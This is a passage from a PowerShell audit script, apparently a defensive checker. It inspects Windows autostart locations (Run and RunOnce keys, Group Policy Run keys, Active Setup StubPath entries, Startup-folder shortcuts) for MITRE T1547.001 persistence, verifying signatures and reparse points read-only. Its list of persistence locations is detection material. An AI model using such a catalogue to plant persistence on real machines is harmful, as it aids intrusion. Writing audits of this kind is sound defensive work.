            public uint nFileSizeHigh, nFileSizeLow, dwReserved0, dwReserved1;
            [MarshalAs(UnmanagedType.ByValTStr, SizeConst = 260)] public string cFileName;
            [MarshalAs(UnmanagedType.ByValTStr, SizeConst = 14)] public string cAlternateFileName;
        }
        [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        static extern IntPtr FindFirstFileW(string name, out WIN32_FIND_DATAW data);
        [DllImport("kernel32.dll")]
        static extern bool FindClose(IntPtr h);
        public static long Get(string path) {
            WIN32_FIND_DATAW d;
            IntPtr h = FindFirstFileW(path, out d);
            if (h == new IntPtr(-1)) { return -1; }
            FindClose(h);
            if ((d.dwFileAttributes & 0x400) == 0) { return 0; }
            return (long)d.dwReserved0;
        }
    }
}
'@
        }
        $p = $Path
        if ($p.Length -ge 248 -and -not $p.StartsWith('\\')) { $p = '\\?\' + $p }
        $r = [DozeSec.ReparseTag]::Get($p)
        if ($r -lt 0) { return $null }
        return [uint32]$r
    } catch { return $null }
}

function Get-DriveKind {
    param([string]$Letter)
    try { return [string](New-Object System.IO.DriveInfo ($Letter + ':\')).DriveType } catch { return '' }
}

# The three questions Get-PathWalk asks of the disk. Each is asked only about
# a path whose every folder above has already been looked at.
#   attributes: "not found" is told apart from every other failure.
$attrLive = {
    param([string]$p)
    try { return @{ Ok = $true; Value = [int][IO.File]::GetAttributes((Get-OpenPath $p)) } }
    catch [System.IO.FileNotFoundException] { return @{ Missing = $true } }
    catch [System.IO.DirectoryNotFoundException] { return @{ Missing = $true } }
    catch [System.UnauthorizedAccessException] { return @{ Ok = $false; Denied = $true; Why = (Get-OneLine $_.Exception.Message) } }
    catch { return @{ Ok = $false; Why = (Get-OneLine $_.Exception.Message) } }
}
#   the reparse tag, read from the listing of the folder above (the link
#   itself is not opened).
$tagLive = { param([string]$p) return (Get-ReparseTag (Get-OpenPath $p)) }
#   the names a folder holds, as the disk spells them. A folder with more
#   names than any program folder has is not listed to the end.
$script:MaxListed = 100000
$listLive = {
    param([string]$dir)
    try {
        $names = New-Object System.Collections.Generic.List[string]
        foreach ($e in [IO.Directory]::EnumerateFileSystemEntries((Get-OpenPath $dir))) {
            $s = [string]$e
            $names.Add($s.Substring($s.LastIndexOf([char]92) + 1))
            if ($names.Count -gt $script:MaxListed) { return @{ Ok = $false; Why = "the folder holds more than $($script:MaxListed) names" } }
        }
        return @{ Ok = $true; Names = @($names.ToArray()) }
    }
    catch [System.IO.DirectoryNotFoundException] { return @{ Missing = $true } }
    catch [System.UnauthorizedAccessException] { return @{ Ok = $false; Denied = $true; Why = (Get-OneLine $_.Exception.Message) } }
    catch { return @{ Ok = $false; Why = (Get-OneLine $_.Exception.Message) } }
}

# Signing a file means reading all of it. No program this check knows is a
# hundredth of this size; a StubPath can name a disk image.
$script:MaxSignedBytes = 268435456

# Facts about one file: signed|unsigned|unverified|absent|unread|dir|reparse.
# Called only through Get-FileFacts, so only for a normalised plain path on a
# local fixed drive.
function Read-ImageFacts {
    param([string]$Path)
    # 1. The walk, before anything is opened: links, and folder names that
    #    end in a space or a period.
    $w = Get-PathWalk $Path $attrLive $tagLive $listLive
    if ($w.State -eq 'reparse') { return @{ State = 'reparse'; Link = [string]$w.Link } }
    if ($w.State -eq 'unread') { return @{ State = 'unread'; Why = [string]$w.Why; Denied = [bool]$w.Denied } }
    $open = Get-OpenPath $Path
    if ($w.State -eq 'absent' -or $w.Leaf -eq 'missing') {
        # Not there. The part of the path that IS there is named the way the
        # disk names it, so a short name cannot hide which folder a file
        # would be placed in.
        $real = $Path
        $have = [string]$w.Have
        if ($have.Length -gt 0 -and $have.Length -le $Path.Length) { $real = (Get-LogicalPath (Get-LongPath (Get-OpenPath $have))) + $Path.Substring($have.Length) }
        if ($w.State -eq 'absent') { return @{ State = 'absent'; RealPath = $real } }
        # The file itself: absent only when its folder also lists no such
        # name. Asked by name and asked by listing are two different
        # questions, and a file hidden from one of them is not "absent".
        $pl = & $listLive ($Path.Substring(0, $Path.LastIndexOf([char]92) + 1))
        if (-not ($pl -is [hashtable])) { return @{ State = 'unread'; Why = 'its folder could not be listed' } }
        if ($pl.Missing) { return @{ State = 'absent'; RealPath = $real } }
        if (-not $pl.Ok) { return @{ State = 'unread'; Why = ('its folder could not be listed, so whether the file is there is not known (' + [string]$pl.Why + ')'); Denied = [bool]$pl.Denied } }
        $leafName = $Path.Substring($Path.LastIndexOf([char]92) + 1)
        foreach ($nm in @($pl.Names)) {
            if (Test-SameName ([string]$nm) $leafName) { return @{ State = 'unread'; Why = 'its folder lists that name, yet asking for the file by name finds nothing' } }
        }
        return @{ State = 'absent'; RealPath = $real }
    }
    # 2. It is there.
    $it = $null
    try { $it = Get-Item -LiteralPath $open -Force -ErrorAction Stop }
    catch { return @{ State = 'unread'; Why = (Get-OneLine $_.Exception.Message) } }
    if ($it.PSIsContainer) { return @{ State = 'dir' } }
    $real = Get-LogicalPath (Get-LongPath $open)
    $size = [long]-1
    try { $size = [long]$it.Length } catch { $size = [long]-1 }
    if ($size -lt 0 -or $size -gt $script:MaxSignedBytes) { return @{ State = 'unverified'; Why = 'the file is larger than 256 MB (or its size could not be read), so its signature was not checked'; RealPath = $real } }
    # 3. Who signed it, by Windows' own answer.
    $sig = $null
    try { $sig = Get-AuthenticodeSignature -LiteralPath $open -ErrorAction Stop }
    catch { return @{ State = 'unverified'; Why = (Get-OneLine $_.Exception.Message); RealPath = $real } }
    if ($null -eq $sig) { return @{ State = 'unverified'; Why = 'no signature answer'; RealPath = $real } }
    if ([string]$sig.Status -cne 'Valid' -or -not $sig.SignerCertificate) { return @{ State = 'unsigned'; Status = [string]$sig.Status; RealPath = $real } }
    # The signer's name, read two ways that must agree. The subject line is
    # text with separators, and a name that holds one ("Microsoft Windows,
    # O=x") must not read as the name before it.
    $subj = [string]$sig.SignerCertificate.Subject
    $cn = $subj
    if ($subj -cmatch '(?:^|,\s*)CN=(.+?)(?:,\s*[A-Za-z0-9.]+=|$)') { $cn = $Matches[1].Trim(' ').Trim('"') }
    $simple = ''
    try { $simple = [string]$sig.SignerCertificate.GetNameInfo([System.Security.Cryptography.X509Certificates.X509NameType]::SimpleName, $false) } catch { $simple = '' }
    if (-not [string]::Equals($cn, $simple, [StringComparison]::Ordinal)) { $cn = "$simple [the certificate's subject reads: $subj]" }
    # The name the file was built under, from its version resource.
    $orig = ''; $product = ''
    try {
        $vi = [System.Diagnostics.FileVersionInfo]::GetVersionInfo($open)
        $orig = [string]$vi.OriginalFilename; $product = [string]$vi.ProductName
    } catch { $orig = ''; $product = '' }
    $os = $false
    try { $os = [bool]$sig.IsOSBinary } catch { $os = $false }
    return @{ State = 'signed'; CN = $cn; RealPath = $real; OriginalName = $orig; ProductName = $product; OsBinary = $os }
}

# One answer per path, and a ceiling on how many files are looked at: past
# it the answer is 'unread' (which is raised), and the gap is said.
$script:MaxLooks = 6000
$script:looks = 0
$script:budgetHit = $false
$script:factCache = New-Object 'System.Collections.Generic.Dictionary[string,object]' ([StringComparer]::Ordinal)
function Get-ImageFacts {
    param([string]$Path)
    if ($script:factCache.ContainsKey($Path)) { return $script:factCache[$Path] }
    if ($script:looks -ge $script:MaxLooks) { $script:budgetHit = $true; return @{ State = 'unread'; Why = "this check had looked at $($script:MaxLooks) files and stopped" } }
    $script:looks++
    $f = Read-ImageFacts $Path
    $script:factCache[$Path] = $f
    return $f
}

# One Installed Components root, through .NET so a component name is never a
# wildcard and one restricted component does not lose the rest. The StubPath
# is read as stored, with its kind: only text is a command. No more
# components are opened than any Windows holds; the rest is counted.
$script:MaxComponents = 4096
function Read-ActiveSetupRoot {
    param([string]$Root, [bool]$Required)
    $out = @{ Root = $Root; Required = $Required; State = 'ok'; Error = ''; Unread = @(); Entries = @(); More = 0 }
    $k = $null; $base = $null
    try {
        if ($Root -cmatch '^[Hh][Kk][Ll][Mm]:\\(.+)$') {
            # Through the 64-bit view on a 64-bit Windows: a 32-bit PowerShell
            # would otherwise be redirected to WOW6432Node and read that
            # twice, never the native key, and still print the all-clear.
            $rel = $Matches[1]
            $view = if ([Environment]::Is64BitOperatingSystem) { [Microsoft.Win32.RegistryView]::Registry64 } else { [Microsoft.Win32.RegistryView]::Default }
            try {
                $base = [Microsoft.Win32.RegistryKey]::OpenBaseKey([Microsoft.Win32.RegistryHive]::LocalMachine, $view)
                $k = $base.OpenSubKey($rel, $false)
            } catch { $out.State = 'unreadable'; $out.Error = ($_.Exception.GetType().Name + ': ' + $_.Exception.Message); return $out }
            if ($null -eq $k) { $out.State = 'nokey'; return $out }
        } else {
            try { $k = Get-Item -LiteralPath $Root -ErrorAction Stop }
            catch {
                if ($_.Exception -is [System.Management.Automation.ItemNotFoundException]) { $out.State = 'nokey'; return $out }
                $out.State = 'unreadable'; $out.Error = ($_.Exception.GetType().Name + ': ' + $_.Exception.Message); return $out
            }
        }
        $names = @()
        try {
            $count = [int]$k.SubKeyCount
            if ($count -gt 50000) { $out.State = 'unreadable'; $out.Error = "it holds $count components, more than any Windows -- not read"; return $out }
            $names = @($k.GetSubKeyNames())
        } catch { $out.State = 'unreadable'; $out.Error = ($_.Exception.GetType().Name + ': ' + $_.Exception.Message); return $out }
        $unread = New-Object System.Collections.Generic.List[string]
        $ents = New-Object System.Collections.Generic.List[object]
        $opened = 0
        foreach ($n in $names) {
            if ($opened -ge $script:MaxComponents) { $out.More = $names.Count - $opened; break }
            $opened++
            $sk = $null
            try {
                $sk = $k.OpenSubKey($n, $false)
                if ($null -eq $sk) { continue }
                $stub = ''; $stubKind = ''
                $has = $false
                foreach ($vn in @($sk.GetValueNames())) { if ([string]::Equals([string]$vn, 'StubPath', [StringComparison]::OrdinalIgnoreCase)) { $has = $true } }
                if ($has) {
                    $stubKind = [string]$sk.GetValueKind('StubPath')
                    if ($stubKind -ceq 'String' -or $stubKind -ceq 'ExpandString') { $stub = [string]$sk.GetValue('StubPath', '', [Microsoft.Win32.RegistryValueOptions]::DoNotExpandEnvironmentNames) }
                }
                $inst = $sk.GetValue('IsInstalled', $null)
                $disp = $sk.GetValue('', $null)
                # Only a DWORD 0 is "switched off": Windows' own entries store
                # IsInstalled as a DWORD. Any other kind is graded as
                # installed, so a REG_SZ "0" cannot read as off while Windows
                # runs it.
                $iv = ''
                if ($null -ne $inst) {
                    $ik = [string]$sk.GetValueKind('IsInstalled')
                    $iv = if ($ik -ceq 'DWord') { [string]$inst } else { "${ik}:" + (@($inst) -join ' ') }
                }
                if ($stubKind.Length -gt 0) { $ents.Add(@{ Key = [string]$n; Name = (Get-OneLine ([string]$disp)); Stub = $stub; StubKind = $stubKind; IsInstalled = $iv }) }
            } catch { $unread.Add([string]$n) }
            finally { if ($sk) { $sk.Close() } }
        }
        $out.Unread = @($unread.ToArray()); $out.Entries = @($ents.ToArray())
        return $out
    } finally {
        if ($k) { try { $k.Close() } catch {} }
        if ($base) { try { $base.Close() } catch {} }
    }
}

# This account's search path for a name without a folder, in the order
# CreateProcess reads it: System32, the 16-bit System folder, the Windows
# folder, then PATH. NOT known here, and said in the lines that depend on it:
# the folder of the program that starts the command (searched first), the
# folder Windows starts it in, and another account's own PATH folders.
$script:MaxPathDirs = 200
# PATH entries that are not full paths (a bare "bin", a %VARIABLE% nothing
# defines): Windows reads them from the folder it starts a command in, which
# is not known here. They are said, not searched, and not called a gap --
# the folder a command starts in is already outside what this check sees.
$script:pathOdd = New-Object System.Collections.Generic.List[string]
function Get-SearchDirs {
    $dirs = New-Object System.Collections.Generic.List[string]
    foreach ($d in @($script:sys32Dir, (Join-WinPath ([string]$env:SystemRoot) 'System'), [string]$env:SystemRoot) + @(([string]$env:PATH) -csplit ';')) {
        $x = ([string]$d).Trim(' ', "`t").Trim('"').Trim(' ', "`t")
        if ($x.Length -eq 0) { continue }
        # A drive path or a network path can be placed (the second is never
        # opened, and is a gap); anything else cannot.
        if ($x -cnotmatch '^[A-Za-z]:[\\/]' -and $x -cnotmatch '^[\\/]{2}') {
            if (-not (Test-InList $x @($script:pathOdd.ToArray()))) { $script:pathOdd.Add($x) }
            continue
        }
        $x = Get-NormalWinPath $x
        if (-not (Test-InList $x @($dirs.ToArray()))) { $dirs.Add($x) }
    }
    return @($dirs.ToArray())
}

$probeLive = { param([string]$p) Get-ImageFacts $p }
$driveKindLive = { param([string]$l) Get-DriveKind $l }
$script:searchDirs = @(Get-SearchDirs)
# Folders on the search path this audit did not look inside, and the names it
# was looking for: a raised gap, because "nothing by that name was found" is
# then not the whole answer.
$script:pathSkipped = New-Object System.Collections.Generic.List[string]
$script:namesAsked = New-Object System.Collections.Generic.List[string]
# The same, for folders this STANDARD-USER token was refused ("access
# denied"): the token explains that, so it is a deferral, counted, and not a
# gap. An administrator's token that is refused has no such explanation.
$script:pathDeferred = New-Object System.Collections.Generic.List[string]
$script:tokenElevated = Get-TokenElevated $Elevated {
    $id = [Security.Principal.WindowsIdentity]::GetCurrent()
    (New-Object Security.Principal.WindowsPrincipal($id)).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
}
# A name without a folder. Every candidate goes through Get-FileFacts like
# any other path, so a PATH folder on a network drive is never opened.
$whichLive = {
    param([string]$n)
    if (-not (Test-InList $n @($script:namesAsked.ToArray()))) { $script:namesAsked.Add($n) }
    $seen = 0
    foreach ($d in $script:searchDirs) {
        $seen++
        if ($seen -gt $script:MaxPathDirs) {
            $rest = "(and $($script:searchDirs.Count - $script:MaxPathDirs) more PATH folders)"
            if (-not (Test-InList $rest @($script:pathSkipped.ToArray()))) { $script:pathSkipped.Add($rest) }
            break
        }
        $c = Join-WinPath $d $n
        $f = Get-FileFacts $c $probeLive $driveKindLive
        $st = [string]$f.State
        if ($st -ceq 'absent' -or $st -ceq 'dir') { continue }
        # A file by that name is there -- readable or not, or itself a link
        # (an app execution alias): that is what Windows would find.
        if (Test-InList $st @('signed', 'unsigned', 'unverified')) { return $c }
        if ($st -ceq 'reparse' -and (Test-Same (Get-AsciiFold ([string]$f.Link)) (Get-AsciiFold (Get-NormalWinPath $c)))) { return $c }
        # The folder itself could not be looked into.
        if ($st -ceq 'unread' -and [bool]$f.Denied -and -not $script:tokenElevated) {
            if (-not (Test-InList $d @($script:pathDeferred.ToArray()))) { $script:pathDeferred.Add($d) }
        } elseif (-not (Test-InList $d @($script:pathSkipped.ToArray()))) { $script:pathSkipped.Add($d) }
    }
    return ''
}
$sysRoot = [string]$env:SystemRoot
$sysDrive = [string]$env:SystemDrive
if ($sysDrive.Length -eq 0) { $sysDrive = $sysRoot.Substring(0, 2) }
$wrote = $true

# The "when:" line for a component key. The registry reader takes '/' in a
# key path for a separator and '.' or '..' for a step, so a key so named
# would have ANOTHER key's time printed beside it; and a 32-bit PowerShell
# is shown the Wow6432Node key under the native key's name. Neither is timed.
function Get-KeyWhen {
    param([string]$Root, [string]$KeyName, [string]$FilePath)
    $kp = ''
    $odd = ($KeyName.Length -eq 0 -or $KeyName.Contains('/') -or $KeyName.Contains('\') -or $KeyName -ceq '.' -or $KeyName -ceq '..' -or $KeyName -cmatch '[\x00-\x1F]')
    if (-not $odd -and -not $script:wow64) { $kp = $Root.TrimEnd('\') + '\' + $KeyName }
    return (Get-WhenLine -KeyPath $kp -FilePath $FilePath)
}

# The Run and RunOnce reader. PINNED: tools\lint_shared_copies.ps1 keeps it
# identical to persistence_eval's copy.
function Read-RunValues {
    param($Base, [string]$SubPath)
    $k = $null
    try {
        try { $k = $Base.OpenSubKey($SubPath, $false) }
        catch {
            $den = ($_.Exception -is [System.Security.SecurityException] -or $_.Exception -is [System.UnauthorizedAccessException] -or ($_.Exception.InnerException -is [System.Security.SecurityException]))
            return @{ State = $(if ($den) { 'denied' } else { 'unreadable' }); Error = ($_.Exception.GetType().Name + ': ' + $_.Exception.Message); Values = @() }
        }
        if ($null -eq $k) { return @{ State = 'nokey'; Error = ''; Values = @() } }
        $vals = New-Object System.Collections.ArrayList
        foreach ($n in @($k.GetValueNames())) {
            # Graded expanded (as Windows runs it), shown raw: for another
            # account %USERPROFILE% expanded here is the AUDITOR's path.
            $raw = $k.GetValue($n, $null, [Microsoft.Win32.RegistryValueOptions]::DoNotExpandEnvironmentNames)
            [void]$vals.Add(@{ Name = $(if ($n) { [string]$n } else { '(Default)' }); Value = [string]$k.GetValue($n); Raw = [string]$raw; Kind = [string]$k.GetValueKind($n) })
        }
        return @{ State = 'ok'; Error = ''; Values = @($vals.ToArray()) }
    } catch {
        return @{ State = 'unreadable'; Error = ($_.Exception.GetType().Name + ': ' + $_.Exception.Message); Values = @() }
    } finally { if ($k) { $k.Close() } }
}

# The Startup readers (-Part Startup). Each opens only a plain file in a
# folder Get-FileFacts already found to be a plain local folder: an item that
# is itself a link (a symbolic link to a server) or a cloud placeholder is
# described from the folder's own listing and never opened.
# A shortcut through WScript.Shell (one object per folder), read-only: its
# stored target, arguments, working folder and icon; none is opened here.
function Read-ShortcutLink {
    param($Shell, [string]$Path)
    try {
        $l = $Shell.CreateShortcut($Path)
        return @{ Ok = $true; Target = [string]$l.TargetPath; Args = [string]$l.Arguments; WorkDir = [string]$l.WorkingDirectory; Icon = [string]$l.IconLocation; Why = '' }
    } catch {
        return @{ Ok = $false; Target = ''; Args = ''; WorkDir = ''; Icon = ''; Why = (Get-OneLine ([string]$_.Exception.Message)) }
    }
}
# An Internet shortcut is INI text: its address is the URL= line of its
# [InternetShortcut] section, read as text (at most 64 KB), never followed. A
# URL= in any other section is not what Windows opens.
function Read-UrlFile {
    param([string]$Path)
    $fs = $null
    try {
        $fs = [IO.File]::Open($Path, [IO.FileMode]::Open, [IO.FileAccess]::Read, [IO.FileShare]::ReadWrite)
        $buf = New-Object byte[] 65536
        $got = $fs.Read($buf, 0, $buf.Length)
        # Windows reads a Unicode INI file too: UTF-16 or UTF-8 with a byte
        # order mark is decoded as such, anything else as the ANSI code page.
        $ms = New-Object IO.MemoryStream ($buf, 0, $got)
        $sr = New-Object IO.StreamReader ($ms, [Text.Encoding]::Default, $true)
        $text = ([string]$sr.ReadToEnd()).Replace([string][char]0xFEFF, '')
        $sr.Dispose()
        $inSection = $false
        foreach ($l in @($text -split "`r?`n")) {
            if ($l -match '^\s*\[(.*)\]\s*$') { $inSection = ([string]$Matches[1]).Trim() -eq 'InternetShortcut'; continue }
            if ($inSection -and $l -match '^\s*URL\s*=(.*)$') { return @{ Ok = $true; Url = ([string]$Matches[1]).Trim(' ', "`t"); Why = '' } }
        }
        return @{ Ok = $true; Url = ''; Why = '' }
    } catch { return @{ Ok = $false; Url = ''; Why = (Get-OneLine ([string]$_.Exception.Message)) } }
    finally { if ($fs) { $fs.Dispose() } }
}
# The files directly in one Startup folder (Windows starts nothing from a
# subfolder of it), each described for Get-StartupReport from the folder's
# own listing first. At most MaxEntries + 1 are read: the report names the
# rest as a gap, and anything that can write the folder cannot stall the
# audit by filling it.
function Read-StartupItems {
    param([string]$Folder)
    $out = @{ State = 'ok'; Error = ''; Items = @(); More = $false }
    $items = New-Object System.Collections.Generic.List[object]
    $sh = $null; $noCom = $false; $noComWhy = ''
    try {
        $di = New-Object IO.DirectoryInfo $Folder
        foreach ($fi in $di.EnumerateFiles()) {
            if ($items.Count -ge ($script:MaxEntries + 1)) { $out.More = $true; break }
            $nm = [string]$fi.Name; $fp = [string]$fi.FullName
            $at = [int]$fi.Attributes
            # ReparsePoint (0x400), Offline (0x1000), RecallOnOpen (0x40000),
            # RecallOnDataAccess (0x400000): a link or a cloud placeholder.
            if ($at -band 0x441400) { $items.Add(@{ Name = $nm; Kind = 'unreadable'; Why = 'a link or a cloud placeholder, which this audit does not open'; Path = $fp; HiddenSystem = $false }); continue }
            $hs = (($at -band 0x2) -ne 0) -and (($at -band 0x4) -ne 0)
            $ext = ([string][IO.Path]::GetExtension($nm)).ToLowerInvariant()
            if ($ext -ceq '.lnk') {
                if ($null -eq $sh -and -not $noCom) {
                    try { $sh = New-Object -ComObject WScript.Shell }
                    catch { $noCom = $true; $noComWhy = ('WScript.Shell, the shortcut reader, is not available: ' + (Get-OneLine ([string]$_.Exception.Message))) }
                }
                # Without it each shortcut is named as not read; the folder's
                # other items are still graded (a hit and a gap are separate).
                if ($noCom) { $items.Add(@{ Name = $nm; Kind = 'unreadable'; Why = $noComWhy; Path = $fp; HiddenSystem = $hs }); continue }
                $r = Read-ShortcutLink $sh $fp
                if ($r.Ok) { $items.Add(@{ Name = $nm; Kind = 'lnk'; Target = $r.Target; Args = $r.Args; WorkDir = $r.WorkDir; Icon = $r.Icon; Path = $fp; HiddenSystem = $hs }) }
                else { $items.Add(@{ Name = $nm; Kind = 'unreadable'; Why = $r.Why; Path = $fp; HiddenSystem = $hs }) }
            } elseif ($ext -ceq '.url') {
                $r = Read-UrlFile $fp
                if ($r.Ok) { $items.Add(@{ Name = $nm; Kind = 'url'; Url = $r.Url; Path = $fp; HiddenSystem = $hs }) }
                else { $items.Add(@{ Name = $nm; Kind = 'unreadable'; Why = $r.Why; Path = $fp; HiddenSystem = $hs }) }
            } else { $items.Add(@{ Name = $nm; Kind = 'file'; Path = $fp; HiddenSystem = $hs }) }
        }
    }
    catch [System.UnauthorizedAccessException] { $out.State = 'denied'; $out.Error = Get-OneLine ([string]$_.Exception.Message); return $out }
    catch { $out.State = 'unreadable'; $out.Error = Get-OneLine ([string]$_.Exception.Message); return $out }
    finally { if ($sh) { [void][Runtime.InteropServices.Marshal]::ReleaseComObject($sh) } }
    $out.Items = @($items.ToArray())
    return $out
}
# The 64-bit PowerShell, run on this script's Startup part with the same
# arguments; it writes the same markers. Exits when it has; returns when there
# is no 64-bit PowerShell to hand over to (then this one grades them).
function Invoke-NativeStartupPart {
    param([string]$Script, [string[]]$Forward)
    $nativePs = Join-Path ([string]$env:windir) 'Sysnative\WindowsPowerShell\v1.0\powershell.exe'
    if (-not (Test-Path -LiteralPath $nativePs -PathType Leaf)) { return }
    '[INFO] Startup folders: this is a 32-bit PowerShell, which is shown shortcuts through the 32-bit shell; the 64-bit PowerShell grades them instead.'
    & $nativePs @(@('-NoProfile', '-NonInteractive', '-ExecutionPolicy', 'Bypass', '-File', $Script) + @($Forward))
    exit 0
}
# Where Windows is told to keep a Startup folder (Explorer\User Shell
# Folders): the raw value, or '' when there is none or it could not be read.
function Read-ShellFolderValue {
    param($Base, [string]$Name)
    $k = $null
    try {
        $k = $Base.OpenSubKey('Software\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders', $false)
        if ($null -eq $k) { return '' }
        return [string]$k.GetValue($Name, '', [Microsoft.Win32.RegistryValueOptions]::DoNotExpandEnvironmentNames)
    } catch { return '' }
    finally { if ($k) { $k.Close() } }
}

# ---- Run and RunOnce (-Part Run) (T1547.001) -----------------------------
if ($Part -eq 'Run') {
    '--- [T1547.001] Run and RunOnce: commands Windows starts at sign-in ---'
    $runSpec = @()
    if ($CiRunKeys.Count) {
        foreach ($ck in $CiRunKeys) {
            $hv = 'HKCU'; if ($ck -cmatch '^HKLM:\\') { $hv = 'HKLM' }
            $runSpec += ,@{ Hive = $hv; Sub = ($ck -replace '^HK(CU|LM):\\', ''); Once = ($ck -match 'RunOnce$') }
        }
    } else {
        $runSpec += ,@{ Hive = 'HKCU'; Sub = 'Software\Microsoft\Windows\CurrentVersion\Run'; Once = $false }
        $runSpec += ,@{ Hive = 'HKCU'; Sub = 'Software\Microsoft\Windows\CurrentVersion\RunOnce'; Once = $true }
        $runSpec += ,@{ Hive = 'HKLM'; Sub = 'Software\Microsoft\Windows\CurrentVersion\Run'; Once = $false }
        $runSpec += ,@{ Hive = 'HKLM'; Sub = 'Software\Microsoft\Windows\CurrentVersion\RunOnce'; Once = $true }
        $runSpec += ,@{ Hive = 'HKCU'; Sub = 'Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Run'; Once = $false }
        $runSpec += ,@{ Hive = 'HKLM'; Sub = 'Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Run'; Once = $false }
        $runSpec += ,@{ Hive = 'HKLM'; Sub = 'Software\Wow6432Node\Microsoft\Windows\CurrentVersion\RunOnce'; Once = $true }
        # Group Policy's "Run these programs at user logon": the same format,
        # honoured by Explorer the same way (MITRE T1547.001).
        $runSpec += ,@{ Hive = 'HKCU'; Sub = 'Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run'; Once = $false }
        $runSpec += ,@{ Hive = 'HKLM'; Sub = 'Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run'; Once = $false }
    }
    # HKLM through its 64-bit view, so a 32-bit host still reads the native
    # key (and Wow6432Node by its own name), not a redirected copy.
    $hklm64 = [Microsoft.Win32.Registry]::LocalMachine
    try { $hklm64 = [Microsoft.Win32.RegistryKey]::OpenBaseKey([Microsoft.Win32.RegistryHive]::LocalMachine, [Microsoft.Win32.RegistryView]::Registry64) } catch { $hklm64 = [Microsoft.Win32.Registry]::LocalMachine }
    $runKeysRead = @()
    foreach ($rs in $runSpec) {
        $base = [Microsoft.Win32.Registry]::CurrentUser
        if ($rs.Hive -ceq 'HKLM') { $base = $hklm64 }
        $rv = Read-RunValues -Base $base -SubPath ([string]$rs.Sub)
        $vs = @(foreach ($one in @($rv.Values)) { @{ Name = [string]$one.Name; Raw = [string]$one.Raw; Kind = [string]$one.Kind } })
        $runKeysRead += ,@{ Key = ([string]$rs.Hive + '\' + [string]$rs.Sub); Hive = [string]$rs.Hive; Once = [bool]$rs.Once; State = [string]$rv.State; Error = [string]$rv.Error; Values = $vs }
    }
    $run = $null; $fault = ''
    $ownRun = @()
    if ($OwnResumeWritten -ceq '1' -and $OwnResumeName.Length -gt 0 -and $OwnResumePath.Length -gt 0) {
        $q = '"' + $OwnResumePath + '"'
        $ownRun = @(@{ Hive = 'HKCU'; Once = $true; Name = $OwnResumeName; Raws = @(($q + ' -resume'), ($q + ' -resume -noAdmin')) })
    }
    try { $run = Get-RunReport -Keys $runKeysRead -Probe $probeLive -DriveKind $driveKindLive -Which $whichLive -SystemRoot $sysRoot -SystemDrive $sysDrive -ProfileRoot ([string]$env:USERPROFILE) -Elevated $script:tokenElevated -Own $ownRun }
    catch { $run = $null; $fault = Get-OneLine ([string]$_.Exception.Message) }
    if (-not ($run -is [hashtable])) {
        $run = @{ Lines = @("[WARNING] Run-key check NOT performed -- this check failed before it could grade the values ($(Get-CleanText $fault)) (T1547.001)."); Sev = 'OK'; Gap = 'WARNING'; Deferred = 0; Hits = @() }
    }
    $runGap = [string]$run.Gap
    $runDeferred = [int]$run.Deferred
    $runLines = @($run.Lines)
    $runExtra = New-Object System.Collections.Generic.List[string]
    if ($script:pathSkipped.Count) {
        $runExtra.Add("[WARNING] Run-key check NOT performed for $($script:pathSkipped.Count) folder(s) on this account's search path: $(Get-CleanText ((@($script:pathSkipped.ToArray()) | Select-Object -First 8) -join '; ')) -- each is reached through a link, is not on a local fixed drive, or could not be read, so this audit did not look inside. Windows would look there for a program that a Run value names without its folder ($(Get-CleanText ((@($script:namesAsked.ToArray()) | Select-Object -First 8) -join ', '))) (T1547.001).")
        $runGap = 'WARNING'
    }
    if ($script:budgetHit) {
        $runExtra.Add("[WARNING] Run-key check NOT performed in full -- this check had looked at $($script:MaxLooks) files and stopped; the values it could not finish are named above as not read (T1547.001).")
        $runGap = 'WARNING'
    }
    if ($script:pathDeferred.Count) {
        $runExtra.Add("[DEFERRED - ADMIN REQUIRED] Run keys: $($script:pathDeferred.Count) folder(s) on this account's search path could not be read from this standard-user token: $(Get-CleanText ((@($script:pathDeferred.ToArray()) | Select-Object -First 8) -join '; ')). An audit run as administrator reads them.")
        $runDeferred++
    }
    # The closing all-clear would be said over an incomplete search: dropped.
    if ($runExtra.Count) { $runLines = @($runLines | Where-Object { $_ -cnotmatch '^\[OK\] Run keys: \d+ command\(s\) graded, none raised' -and $_ -cnotmatch '^\[INFO\] Run keys: no Run or RunOnce command was found' }) }
    $runLines
    $runExtra.ToArray()
    if ($run.Sev -ne 'OK') {
        Write-WhenCaveat
        foreach ($h in @($run.Hits)) {
            $fp = ''
            if ($h.File) { $fp = Get-OpenPath ([string]$h.File) }
            # A 32-bit PowerShell is shown HKLM's Wow6432Node key under the
            # native key's name: that key's time is not printed (Get-KeyWhen).
            $kp = (([string]$h.Key) -replace '^(HKCU|HKLM)\\', '$1:\')
            if ($script:wow64 -and ([string]$h.Key) -cmatch '^HKLM\\') { $kp = '' }
            $w = Get-WhenLine -KeyPath $kp -FilePath $fp
            if ($w) { "  $(Get-CleanText ([string]$h.Key + '\' + [string]$h.Name))" + $w.Substring(1) }
        }
    }
    if (-not (Write-Marker -Name 'cmdline_run' -Sev $run.Sev)) { $wrote = $false }
    if (-not (Write-Marker -Name 'cmdline_run_gap' -Sev $runGap)) { $wrote = $false }
    if ($runDeferred -gt 0) { if (-not (Write-Marker -Name 'cmdline_run_deferred' -Sev ([string]$runDeferred))) { $wrote = $false } }
    if ($wrote) { [void](Write-Marker -Name 'cmdline_run_done' -Sev 'done') }
    else { "[INFO] A marker file could not be written to $(Get-CleanText $MarkerDir): the audit records the Run-key check as having produced no verdict." }
    exit 0
}

# ---- Startup folders (-Part Startup) (T1547.001) -------------------------
if ($Part -eq 'Startup') {
    # A 32-bit PowerShell on a 64-bit Windows is shown shortcuts through the
    # 32-bit shell, which reads a target stored under Program Files as the x86
    # folder: the 64-bit PowerShell runs this part instead, with the same
    # arguments, writing the same markers.
    if ($script:wow64) {
        # (A trailing backslash before the closing quote would escape it on
        # the child's command line.)
        $fwd = @('-Part', 'Startup', '-MarkerDir', $MarkerDir.TrimEnd('\'))
        if ($CiStartupUser.Length -gt 0) { $fwd += @('-CiStartupUser', $CiStartupUser) }
        if ($CiStartupCommon.Length -gt 0) { $fwd += @('-CiStartupCommon', $CiStartupCommon) }
